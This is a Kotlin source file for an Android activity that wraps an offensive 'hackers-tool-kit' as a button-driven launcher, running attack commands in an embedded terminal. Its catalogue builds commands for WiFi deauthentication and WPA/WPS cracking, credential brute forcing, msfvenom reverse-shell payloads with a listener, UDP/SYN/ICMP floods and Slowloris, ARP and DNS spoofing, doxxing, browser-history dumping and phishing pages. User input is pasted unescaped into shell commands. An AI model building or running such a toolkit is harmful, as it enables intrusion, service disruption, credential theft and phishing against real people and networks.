package com.blazy.app

import android.app.AlertDialog
import android.os.Bundle
import android.view.LayoutInflater
import android.view.View
import android.view.ViewGroup
import android.webkit.*
import android.widget.*
import androidx.annotation.SuppressLint
import androidx.appcompat.app.AppCompatActivity
import com.blazy.app.core.TerminalSession
import com.blazy.app.databinding.ActivityHtkBinding

// ── Data model ────────────────────────────────────────────────────────────────

data class HtkParam(val label: String, val hint: String, val default: String = "")

data class HtkTool(
    val id: String,
    val label: String,
    val emoji: String,
    val desc: String,
    val params: List<HtkParam> = emptyList(),
    val buildCmd: (Map<String, String>) -> String
)

data class HtkCategory(val name: String, val emoji: String, val tools: List<HtkTool>)

// ── Tool catalogue (ported from htk.py) ──────────────────────────────────────

val HTK_CATEGORIES: List<HtkCategory> = listOf(

    HtkCategory("Network", "🌐", listOf(
        HtkTool("port", "Port Scan", "🔍", "nmap target", listOf(HtkParam("Target", "ip or host"))) { p ->
            "nmap ${p["Target"]}"
        },
        HtkTool("specscan", "Spec Scan", "🔬", "nmap -sV -A", listOf(HtkParam("Target", "ip or host"))) { p ->
            "nmap -sV -A ${p["Target"]}"
        },
        HtkTool("scannet", "Scan Network", "📡", "nmap local net", listOf(HtkParam("Network", "e.g. 192.168.1.0/24"))) { p ->
            "nmap ${p["Network"]}"
        },
        HtkTool("pingen", "Ping Sweep", "📶", "nmap ping sweep", listOf(HtkParam("Network", "e.g. 192.168.1.0/24"))) { p ->
            "nmap -sn ${p["Network"]}"
        },
        HtkTool("myip", "My IP", "🏠", "show local/router IP") { _ ->
            "ip -4 route show default; hostname -I"
        },
        HtkTool("ipgrab", "IP Lookup", "📌", "resolve host→IP", listOf(HtkParam("Host", "hostname or domain"))) { p ->
            "nslookup ${p["Host"]}; getent hosts ${p["Host"]}"
        },
        HtkTool("netdev", "Net Devices", "📋", "list interfaces") { _ ->
            "ip link show; ifconfig 2>/dev/null || ip addr"
        },
        HtkTool("sysinfo", "Sys Info", "💻", "OS & hardware info") { _ ->
            "uname -a; free -h; df -h"
        }
    )),

    HtkCategory("WiFi", "📶", listOf(
        HtkTool("mon", "Monitor On", "👁", "set iface to monitor mode", listOf(HtkParam("Interface", "e.g. wlan0"))) { p ->
            "airmon-ng start ${p["Interface"]}"
        },
        HtkTool("monoff", "Monitor Off", "🚫", "disable monitor mode", listOf(HtkParam("Interface", "e.g. wlan0mon"))) { p ->
            "airmon-ng stop ${p["Interface"]}"
        },
        HtkTool("wifite", "Wifite", "🔑", "auto WiFi attack") { _ ->
            "wifite"
        },
        HtkTool("reaver", "Reaver WPS", "🔓", "WPS brute force",
            listOf(HtkParam("BSSID", "AP MAC"), HtkParam("Interface", "wlan0mon"))) { p ->
            "reaver -i ${p["Interface"]} -b ${p["BSSID"]} -vv"
        },
        HtkTool("deauth", "Deauth", "⚡", "deauthentication attack",
            listOf(HtkParam("BSSID", "AP MAC"), HtkParam("Client", "client MAC or FF:FF:FF:FF:FF:FF"), HtkParam("Interface", "wlan0mon"))) { p ->
            "aireplay-ng -0 0 -a ${p["BSSID"]} -c ${p["Client"]} ${p["Interface"]}"
        },
        HtkTool("aircrack", "Aircrack", "🗝", "crack WPA handshake",
            listOf(HtkParam("BSSID", "AP MAC"), HtkParam("Handshake", "path to .cap file"), HtkParam("Wordlist", "path to wordlist"), HtkParam("Interface", "wlan0mon"))) { p ->
            "aircrack-ng -b ${p["BSSID"]} -w ${p["Wordlist"]} ${p["Handshake"]}"
        },
        HtkTool("macc", "MAC Changer", "🎭", "randomise MAC",
            listOf(HtkParam("Interface", "e.g. wlan0"))) { p ->
            "ifconfig ${p["Interface"]} down; macchanger -r ${p["Interface"]}; ifconfig ${p["Interface"]} up"
        },
        HtkTool("macoff", "MAC Reset", "🔄", "restore original MAC",
            listOf(HtkParam("Interface", "e.g. wlan0"))) { p ->
            "ifconfig ${p["Interface"]} down; macchanger -p ${p["Interface"]}; ifconfig ${p["Interface"]} up"
        }
    )),

    HtkCategory("Web", "🕸", listOf(
        HtkTool("dirscan", "Dir Scan", "📂", "web directory brute force",
            listOf(HtkParam("Target URL", "https://example.com"))) { p ->
            "dirb ${p["Target URL"]}"
        },
        HtkTool("sslscan", "SSL Scan", "🔒", "SSL/TLS vulnerability scan",
            listOf(HtkParam("Target", "hostname:443"))) { p ->
            "sslscan ${p["Target"]}"
        },
        HtkTool("wafwoof", "WAF Detect", "🛡", "detect WAF/firewall",
            listOf(HtkParam("Target", "http://example.com"))) { p ->
            "wafw00f ${p["Target"]}"
        },
        HtkTool("cloud", "Cloudflare Bypass", "☁", "detect CF + bypass",
            listOf(HtkParam("Target", "example.com"))) { p ->
            "nmap --script http-waf-detect ${p["Target"]}; nmap --script http-headers ${p["Target"]}"
        },
        HtkTool("sshver", "SSH Version", "🔑", "check SSH version",
            listOf(HtkParam("Target", "ip or host"), HtkParam("Port", "22"))) { p ->
            "nmap -p ${p["Port"]} --script ssh-hostkey,sshv1 ${p["Target"]}"
        },
        HtkTool("mysqlv", "MySQL Version", "🗄", "check MySQL version",
            listOf(HtkParam("Target", "ip or host"), HtkParam("Port", "3306"))) { p ->
            "nmap -p ${p["Port"]} --script mysql-info ${p["Target"]}"
        },
        HtkTool("nscript", "Nmap Script", "📜", "run custom nmap script",
            listOf(HtkParam("Target", "ip or host"), HtkParam("Script", "vuln"))) { p ->
            "nmap --script ${p["Script"]} ${p["Target"]}"
        },
        HtkTool("info", "Site Info", "ℹ", "whois + DNS info",
            listOf(HtkParam("Domain", "example.com"))) { p ->
            "whois ${p["Domain"]}; dig ${p["Domain"]} ANY; nslookup ${p["Domain"]}"
        }
    )),

    HtkCategory("Brute Force", "🔨", listOf(
        HtkTool("hydra", "Hydra", "🐍", "multi-protocol brute force",
            listOf(HtkParam("Target", "ip or host"), HtkParam("Service", "ssh/ftp/http-post-form/etc"),
                   HtkParam("Userlist", "/path/to/users.txt"), HtkParam("Passlist", "/path/to/pass.txt"))) { p ->
            "hydra -L ${p["Userlist"]} -P ${p["Passlist"]} ${p["Target"]} ${p["Service"]}"
        },
        HtkTool("medusa", "Medusa", "🧟", "parallel brute force",
            listOf(HtkParam("Target", "ip"), HtkParam("User", "admin"), HtkParam("Passlist", "/path/to/pass.txt"), HtkParam("Module", "ssh"))) { p ->
            "medusa -h ${p["Target"]} -u ${p["User"]} -P ${p["Passlist"]} -M ${p["Module"]}"
        },
        HtkTool("brutex", "BruteX", "💣", "auto brute force all services",
            listOf(HtkParam("Target", "ip"))) { p ->
            "brutex ${p["Target"]}"
        },
        HtkTool("blazy", "Blazy (Web)", "⚡", "web login brute force",
            listOf(HtkParam("URL", "https://site.com/login"))) { p ->
            "python3 ~/hackers-tool-kit/blazy.py -i ${p["URL"]}"
        },
        HtkTool("cupp", "CUPP", "📖", "custom wordlist generator",
            listOf(HtkParam("Mode", "-i (interactive) or -w wordlist"))) { p ->
            "cupp ${p["Mode"]}"
        },
        HtkTool("crunch", "Crunch", "🔢", "wordlist generator",
            listOf(HtkParam("Min len", "6"), HtkParam("Max len", "8"),
                   HtkParam("Charset", "abc123"), HtkParam("Output file", "wordlist.txt"))) { p ->
            "crunch ${p["Min len"]} ${p["Max len"]} ${p["Charset"]} -o ${p["Output file"]}"
        }
    )),

    HtkCategory("MSF", "💀", listOf(
        HtkTool("msfex", "MSF Exploits", "🎯", "search metasploit exploits",
            listOf(HtkParam("Search term", "eternalblue"))) { p ->
            "msfconsole -x 'search ${p["Search term"]}'"
        },
        HtkTool("msfpa", "MSF Payloads", "📦", "list/generate payloads",
            listOf(HtkParam("Payload", "windows/meterpreter/reverse_tcp"),
                   HtkParam("LHOST", "192.168.1.1"), HtkParam("LPORT", "4444"),
                   HtkParam("Format", "exe"), HtkParam("Output", "shell.exe"))) { p ->
            "msfvenom -p ${p["Payload"]} LHOST=${p["LHOST"]} LPORT=${p["LPORT"]} -f ${p["Format"]} -o ${p["Output"]}"
        },
        HtkTool("msfau", "MSF Auxiliary", "🔧", "run auxiliary module",
            listOf(HtkParam("Module", "auxiliary/scanner/portscan/tcp"),
                   HtkParam("RHOSTS", "192.168.1.0/24"))) { p ->
            "msfconsole -x 'use ${p["Module"]}; set RHOSTS ${p["RHOSTS"]}; run'"
        },
        HtkTool("multih", "Multi Handler", "🎣", "listener/multi handler",
            listOf(HtkParam("Payload", "windows/meterpreter/reverse_tcp"),
                   HtkParam("LHOST", "0.0.0.0"), HtkParam("LPORT", "4444"))) { p ->
            "msfconsole -x 'use exploit/multi/handler; set PAYLOAD ${p["Payload"]}; set LHOST ${p["LHOST"]}; set LPORT ${p["LPORT"]}; run'"
        },
        HtkTool("payload", "Payload Maker", "💣", "msfvenom payload builder",
            listOf(HtkParam("OS", "linux/android/windows"), HtkParam("LHOST", "192.168.1.1"),
                   HtkParam("LPORT", "4444"), HtkParam("Format", "apk/exe/py"),
                   HtkParam("Output", "payload.apk"))) { p ->
            val plMap = mapOf("android" to "android/meterpreter/reverse_tcp",
                              "linux" to "linux/x86/meterpreter/reverse_tcp",
                              "windows" to "windows/meterpreter/reverse_tcp")
            val pl = plMap[p["OS"]] ?: "linux/x86/meterpreter/reverse_tcp"
            "msfvenom -p $pl LHOST=${p["LHOST"]} LPORT=${p["LPORT"]} -f ${p["Format"]} -o ${p["Output"]}"
        },
        HtkTool("phpload", "PHP Payload", "🐘", "PHP reverse shell payload",
            listOf(HtkParam("LHOST", "192.168.1.1"), HtkParam("LPORT", "4444"), HtkParam("Output", "shell.php"))) { p ->
            "msfvenom -p php/meterpreter_reverse_tcp LHOST=${p["LHOST"]} LPORT=${p["LPORT"]} -f raw -o ${p["Output"]}"
        },
        HtkTool("pyload", "Python Payload", "🐍", "Python reverse shell",
            listOf(HtkParam("LHOST", "192.168.1.1"), HtkParam("LPORT", "4444"), HtkParam("Output", "shell.py"))) { p ->
            "msfvenom -p python/meterpreter/reverse_tcp LHOST=${p["LHOST"]} LPORT=${p["LPORT"]} -f raw -o ${p["Output"]}"
        }
    )),

    HtkCategory("DoS", "💥", listOf(
        HtkTool("udp", "UDP Flood", "🌊", "UDP denial-of-service",
            listOf(HtkParam("Target", "ip"), HtkParam("Port", "80"))) { p ->
            "hping3 --udp -p ${p["Port"]} --flood ${p["Target"]}"
        },
        HtkTool("tcp", "TCP Flood", "🌊", "TCP denial-of-service",
            listOf(HtkParam("Target", "ip"), HtkParam("Port", "80"))) { p ->
            "hping3 -p ${p["Port"]} --flood ${p["Target"]}"
        },
        HtkTool("syn", "SYN Flood", "🌊", "SYN denial-of-service",
            listOf(HtkParam("Target", "ip"), HtkParam("Port", "80"))) { p ->
            "hping3 -S -p ${p["Port"]} --flood ${p["Target"]}"
        },
        HtkTool("slowl", "Slowloris", "🐌", "HTTP slowloris attack",
            listOf(HtkParam("Target", "ip or host"), HtkParam("Port", "80"), HtkParam("Sockets", "500"))) { p ->
            "slowhttptest -c ${p["Sockets"]} -H -g -o slowhttp -i 10 -r 200 -t GET -u http://${p["Target"]}:${p["Port"]} -x 24 -p 3"
        },
        HtkTool("ping", "ICMP Flood", "📡", "ping/ICMP flood",
            listOf(HtkParam("Target", "ip"))) { p ->
            "hping3 --icmp --flood ${p["Target"]}"
        }
    )),

    HtkCategory("OSINT", "🕵", listOf(
        HtkTool("pidox", "Dox", "📋", "gather info on target",
            listOf(HtkParam("Target", "username or real name"))) { p ->
            "echo 'Searching: ${p["Target"]}'; whois ${p["Target"]} 2>/dev/null; nslookup ${p["Target"]} 2>/dev/null"
        },
        HtkTool("foxhis", "Firefox History", "🦊", "dump Firefox history") { _ ->
            "find / -name 'places.sqlite' 2>/dev/null; sqlite3 ~/.mozilla/firefox/*.default/places.sqlite 'SELECT url FROM moz_places ORDER BY visit_count DESC LIMIT 50' 2>/dev/null"
        },
        HtkTool("rhawk", "Red Hawk", "🦅", "recon + info gathering",
            listOf(HtkParam("Target", "example.com"))) { p ->
            "php /root/hackers-tool-kit/redhawk/rhawk.php; echo '${p["Target"]}'"
        },
        HtkTool("datalist", "DB Info", "🗄", "show database info") { _ ->
            "mysql -u root -e 'show databases;' 2>/dev/null || echo 'MySQL not available'"
        }
    )),

    HtkCategory("Spoof / MITM", "🎭", listOf(
        HtkTool("arpspoof", "ARP Spoof", "☠", "ARP poisoning MITM",
            listOf(HtkParam("Interface", "eth0"), HtkParam("Target", "victim IP"), HtkParam("Gateway", "router IP"))) { p ->
            "echo 1 > /proc/sys/net/ipv4/ip_forward; arpspoof -i ${p["Interface"]} -t ${p["Target"]} ${p["Gateway"]}"
        },
        HtkTool("dnsspoof", "DNS Spoof", "☣", "DNS spoofing with bettercap",
            listOf(HtkParam("Domain 1", "example.com"), HtkParam("Domain 2", "login.example.com"), HtkParam("Redirect to", "192.168.1.100"))) { p ->
            "echo 'net.sniff on' > /tmp/dns.cap; echo 'set dns.spoof.domains ${p["Domain 1"]},${p["Domain 2"]}' >> /tmp/dns.cap; echo 'set dns.spoof.address ${p["Redirect to"]}' >> /tmp/dns.cap; echo 'dns.spoof on' >> /tmp/dns.cap; bettercap -caplet /tmp/dns.cap"
        },
        HtkTool("dnsspoofall", "DNS Spoof All", "💀", "spoof all DNS queries",
            listOf(HtkParam("Domain 1", "*.example.com"), HtkParam("Domain 2", "*.victim.com"), HtkParam("Redirect to", "192.168.1.100"))) { p ->
            "echo 'net.sniff on' > /tmp/dnsall.cap; echo 'set dns.spoof.domains ${p["Domain 1"]},${p["Domain 2"]}' >> /tmp/dnsall.cap; echo 'set dns.spoof.all true' >> /tmp/dnsall.cap; echo 'dns.spoof on' >> /tmp/dnsall.cap; bettercap -caplet /tmp/dnsall.cap"
        },
        HtkTool("traff", "Traffic Sniff", "👃", "sniff network traffic",
            listOf(HtkParam("Interface", "eth0"))) { p ->
            "tcpdump -i ${p["Interface"]} -n"
        }
    )),

    HtkCategory("Crypto", "🔐", listOf(
        HtkTool("hashid", "Hash ID", "🔍", "identify hash type",
            listOf(HtkParam("Hash", "5f4dcc3b5aa765d61d8327deb882cf99"))) { p ->
            "echo '${p["Hash"]}' | hashid; echo '${p["Hash"]}' | hash-identifier 2>/dev/null"
        },
        HtkTool("vpn", "VPN On", "🛡", "start VPN/proxychains") { _ ->
            "service openvpn start 2>/dev/null || echo 'OpenVPN not installed. Try: apt install openvpn'"
        },
        HtkTool("vpnoff", "VPN Off", "🔓", "stop VPN") { _ ->
            "service openvpn stop 2>/dev/null || killall openvpn 2>/dev/null"
        },
        HtkTool("chains", "Proxychains", "⛓", "run command through proxychains",
            listOf(HtkParam("Command", "nmap example.com"))) { p ->
            "proxychains ${p["Command"]}"
        },
        HtkTool("anonon", "Anon Mode On", "🕶", "start Tor + proxychains") { _ ->
            "service tor start; echo 'Tor started. Use proxychains for anonymity.'"
        },
        HtkTool("anonoff", "Anon Mode Off", "👁", "stop Tor") { _ ->
            "service tor stop"
        }
    )),

    HtkCategory("Phishing", "🎣", listOf(
        HtkTool("phish", "Shellphish", "🐚", "automated phishing pages") { _ ->
            "bash ~/shellphish/shellphish.sh 2>/dev/null || echo 'Install: git clone https://github.com/suljot/shellphish ~/shellphish'"
        },
        HtkTool("aserver", "Apache Start", "🌐", "start Apache server") { _ ->
            "service apache2 start; echo 'Apache running at http://localhost'"
        }
    )),

    HtkCategory("System", "⚙", listOf(
        HtkTool("update", "Update HTK", "⬆", "git pull latest HTK") { _ ->
            "cd ~/hackers-tool-kit && git pull origin master"
        },
        HtkTool("connect", "SSH Connect", "🔗", "connect to remote SSH",
            listOf(HtkParam("User", "root"), HtkParam("Host", "192.168.1.1"), HtkParam("Port", "22"))) { p ->
            "ssh -p ${p["Port"]} ${p["User"]}@${p["Host"]}"
        },
        HtkTool("compilec", "Compile C", "⚙", "compile C file",
            listOf(HtkParam("Source file", "exploit.c"), HtkParam("Output", "exploit"))) { p ->
            "gcc ${p["Source file"]} -o ${p["Output"]}"
        },
        HtkTool("source", "HTK Source", "📄", "view HTK source") { _ ->
            "cat ~/hackers-tool-kit/htk.py | less"
        },
        HtkTool("htk_run", "Run HTK", "🚀", "launch HTK directly") { _ ->
            "cd ~/hackers-tool-kit && python htk.py 2>/dev/null || python3 htk.py"
        },
        HtkTool("htk_install", "Install HTK", "📥", "clone + install HTK") { _ ->
            "cd ~ && git clone https://github.com/unkn0wnh4ckr/hackers-tool-kit.git && cd hackers-tool-kit && pip install -r requirements.txt 2>/dev/null || pip3 install requests && echo 'HTK installed!'"
        }
    ))
)

// ── Activity ──────────────────────────────────────────────────────────────────

class HtkActivity : AppCompatActivity() {

    private lateinit var b: ActivityHtkBinding
    private lateinit var terminal: TerminalSession

    @SuppressLint("SetJavaScriptEnabled", "AddJavascriptInterface")
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        b = ActivityHtkBinding.inflate(layoutInflater)
        setContentView(b.root)
        setSupportActionBar(b.toolbar)
        supportActionBar?.apply { title = "⚡ HTK + Blazy"; setDisplayHomeAsUpEnabled(true) }

        setupTerminal()
        setupCategories()

        // Auto-install HTK on first run
        terminal.write("ls ~/hackers-tool-kit/htk.py 2>/dev/null || (echo '📥 HTK not found. Run \"Install HTK\" button to clone it.' && echo '')")
    }

    // ── Terminal ──────────────────────────────────────────────────────────────

    inner class TermBridge {
        @JavascriptInterface fun writeInput(d: String) = terminal.write(d)
        @JavascriptInterface fun copilotSuggest(q: String) = terminal.copilotSuggest(q)
        @JavascriptInterface fun copilotExplain(c: String) = terminal.copilotExplain(c)
        @JavascriptInterface fun onResize(cols: Int, rows: Int) = terminal.resize(cols, rows)
    }

    @SuppressLint("SetJavaScriptEnabled", "AddJavascriptInterface")
    private fun setupTerminal() {
        terminal = TerminalSession(
            context = this,
            onOutput = { text ->
                val escaped = text.replace("\\", "\\\\").replace("'", "\\'")
                b.webviewTerminal.post {
                    b.webviewTerminal.evaluateJavascript("writeOutput('$escaped')", null)
                }
            },
            onExit = { code ->
                b.webviewTerminal.post {
                    b.webviewTerminal.evaluateJavascript(
                        "writeOutput('\\r\\n[exited: $code]\\r\\n')", null)
                }
            }
        )

        b.webviewTerminal.apply {
            settings.javaScriptEnabled = true
            settings.domStorageEnabled = true
            addJavascriptInterface(TermBridge(), "Android")
            webViewClient = object : WebViewClient() {
                override fun onPageFinished(view: WebView, url: String) { terminal.start() }
            }
            loadUrl("file:///android_asset/terminal/terminal.html")
        }
    }

    // ── Category tabs + tool grid ─────────────────────────────────────────────

    private fun setupCategories() {
        // Category tabs
        val tabGroup = b.categoryTabs
        HTK_CATEGORIES.forEachIndexed { i, cat ->
            val tab = layoutInflater.inflate(R.layout.item_category_tab, tabGroup, false) as TextView
            tab.text = "${cat.emoji} ${cat.name}"
            tab.setOnClickListener { showCategory(i) }
            tabGroup.addView(tab)
        }
        showCategory(0)
    }

    private fun showCategory(index: Int) {
        val cat = HTK_CATEGORIES[index]
        val grid = b.toolGrid
        grid.removeAllViews()
        cat.tools.forEach { tool -> grid.addView(buildToolButton(tool)) }

        // Highlight active tab
        (0 until b.categoryTabs.childCount).forEach { i ->
            val tv = b.categoryTabs.getChildAt(i) as? TextView ?: return@forEach
            tv.setBackgroundResource(if (i == index) R.drawable.bg_tab_active else R.drawable.bg_tab_inactive)
        }
    }

    private fun buildToolButton(tool: HtkTool): View {
        val btn = layoutInflater.inflate(R.layout.item_tool_button, b.toolGrid, false)
        btn.findViewById<TextView>(R.id.tv_tool_emoji).text = tool.emoji
        btn.findViewById<TextView>(R.id.tv_tool_label).text = tool.label
        btn.findViewById<TextView>(R.id.tv_tool_desc).text = tool.desc
        btn.setOnClickListener { launchTool(tool) }
        return btn
    }

    // ── Tool launcher: collect params → run command ───────────────────────────

    private fun launchTool(tool: HtkTool) {
        if (tool.params.isEmpty()) {
            val cmd = tool.buildCmd(emptyMap())
            runInTerminal(tool.label, cmd)
            return
        }
        showParamDialog(tool) { values -> runInTerminal(tool.label, tool.buildCmd(values)) }
    }

    private fun showParamDialog(tool: HtkTool, onConfirm: (Map<String, String>) -> Unit) {
        val ctx = this
        val layout = LinearLayout(ctx).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 24, 48, 0)
        }
        val fields = tool.params.map { param ->
            val label = TextView(ctx).apply {
                text = param.label
                setTextColor(0xFF58A6FF.toInt())
                textSize = 13f
            }
            val edit = EditText(ctx).apply {
                hint = param.hint
                setText(param.default)
                setTextColor(0xFFC9D1D9.toInt())
                setHintTextColor(0xFF484F58.toInt())
            }
            layout.addView(label)
            layout.addView(edit)
            param.label to edit
        }
        AlertDialog.Builder(ctx, R.style.Dialog_HTK)
            .setTitle("${tool.emoji} ${tool.label}")
            .setMessage(tool.desc)
            .setView(layout)
            .setPositiveButton("▶ Run") { _, _ ->
                val values = fields.associate { (name, edit) -> name to edit.text.toString().trim() }
                onConfirm(values)
            }
            .setNegativeButton("Cancel", null)
            .show()
    }

    private fun runInTerminal(toolName: String, cmd: String) {
        terminal.write("echo ''; echo '━━━━━━━━ $toolName ━━━━━━━━'")
        terminal.write(cmd)
    }

    override fun onSupportNavigateUp(): Boolean { finish(); return true }

    override fun onDestroy() {
        super.onDestroy()
        terminal.destroy()
    }
}
